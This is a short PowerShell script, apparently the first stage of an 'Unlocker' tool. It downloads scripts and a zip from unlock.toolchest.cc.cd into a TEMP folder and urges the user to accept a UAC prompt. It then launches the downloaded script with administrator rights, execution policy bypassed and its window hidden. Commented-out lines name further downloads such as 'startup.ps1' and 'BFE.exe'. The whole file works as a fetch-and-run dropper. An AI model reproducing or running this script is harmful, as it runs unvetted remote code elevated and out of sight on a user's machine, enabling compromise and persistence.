#????
function Downl($a) {
    (New-Object Net.WebClient).DownloadFile("https://unlock.toolchest.cc.cd/$a", "$env:TEMP\Unlocker\$a")
}

#Net
try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
} catch {
    [Net.ServicePointManager]::SecurityProtocol = 3072
}
#[System.Net.ServicePointManager]::SecurityProtocol = [System.Net.SecurityProtocolType]::Tls12
New-Item -ItemType Directory -Force -Path "$env:TEMP\Unlocker" | Out-Null

Downl "second-set.ps1"
Downl "AllFiles.zip"
<#
Downl "longer.ps1"
Downl "minute-check.ps1"
Downl "github-cmd.ps1"
Downl "startup.ps1"
Downl "winrec.exe"
Downl "BFE.exe"
#>

Write-Output "There may be a UAC window,please press 'Yes' to accept our future operation."
Pause

Start-Process powershell.exe -ArgumentList "-ExecutionPolicy Bypass -WindowStyle Hidden -File `"$env:TEMP\Unlocker\second-set.ps1`"" -Verb RunAs

exit(0)




<#
(New-Object Net.WebClient).DownloadFile('https://unlock.toolchest.cc.cd/main-set.ps1', "$env:TEMP\Unlocker\main-set.ps1")
(New-Object Net.WebClient).DownloadFile('https://unlock.toolchest.cc.cd/first-prepare.ps1', "$env:TEMP\Unlocker\first-prepare.ps1")
#>
#(New-Object System.Net.WebClient).DownloadFile('http://unlock.toolchest.cc.cd/file.zip', '')
